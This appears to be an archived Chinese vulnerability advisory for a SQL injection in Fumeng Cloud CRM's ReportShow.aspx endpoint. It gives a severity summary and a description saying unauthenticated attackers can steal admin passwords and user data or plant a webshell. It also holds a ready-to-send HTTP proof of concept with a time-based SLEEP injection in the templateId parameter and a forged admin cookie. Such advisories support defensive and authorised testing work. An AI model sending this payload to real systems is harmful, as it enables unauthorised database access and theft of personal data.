---
title: 孚盟云CRM ReportShow.aspx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 孚盟云
product: 孚盟云CRM
published: '2025-10-17'
poc: Public
language: http
source: https://gobysec.net/updates#Fumeng-Cloud
biupoc_url: https://poc.biu.life/ti/4xX0ZbNktVlA2idIvtbvBOHAkU4WYd9fJgLh9O79rDvJ2Af4ZkKrpOKcJr15hyIYhEfVvEijRafsyX5GQiMDaf5GOe6cEmnw
references:
- https://mrxn.net/jswz/fumacrm-ReportShow-sqli.html
- https://cn-sec.com/archives/4556724.html
- https://www.ddpoc.com/DVB-2025-9327.html
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5/page/6
- https://www.gm7.org/archives/32778
- https://cn-sec.com/archives/tag/%E5%AD%9A%E7%9B%9F%E4%BA%91
- https://avd.aliyun.com/detail?id=AVD-2021-900191
---

# 孚盟云CRM ReportShow.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4xX0ZbNktVlA2idIvtbvBOHAkU4WYd9fJgLh9O79rDvJ2Af4ZkKrpOKcJr15hyIYhEfVvEijRafsyX5GQiMDaf5GOe6cEmnw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云CRM
- **收录日期**：2025-10-17
- **PoC 状态**：Public

## 描述

上海孚盟软件有限公司是一家专业的外贸SaaS服务和行业解决方案提供商。其旗下产品孚盟云ReportShow.aspx接口存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用 SQL注入漏洞获取数据库中的信息(例如，管理员后台密码、站点的用户个人信息)之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
GET /m/Dingding/ActiveReport/ReportShow.aspx?templateId=1'%3BSELECT%2BSLEEP(8)%23 HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Cookie: UserCookie={"empId":"admin","corpId": "1","loginUser":"admin"}
User-Agent: Mozilla/5.0 (Fedora; Linux i686) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2025/2025_孚盟云crm-reportshow-aspx-sql-注入漏洞.http`](../../pocs/2025/2025_孚盟云crm-reportshow-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Fumeng-Cloud
- https://mrxn.net/jswz/fumacrm-ReportShow-sqli.html
- https://cn-sec.com/archives/4556724.html
- https://www.ddpoc.com/DVB-2025-9327.html
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5/page/6
- https://www.gm7.org/archives/32778
- https://cn-sec.com/archives/tag/%E5%AD%9A%E7%9B%9F%E4%BA%91
- https://avd.aliyun.com/detail?id=AVD-2021-900191
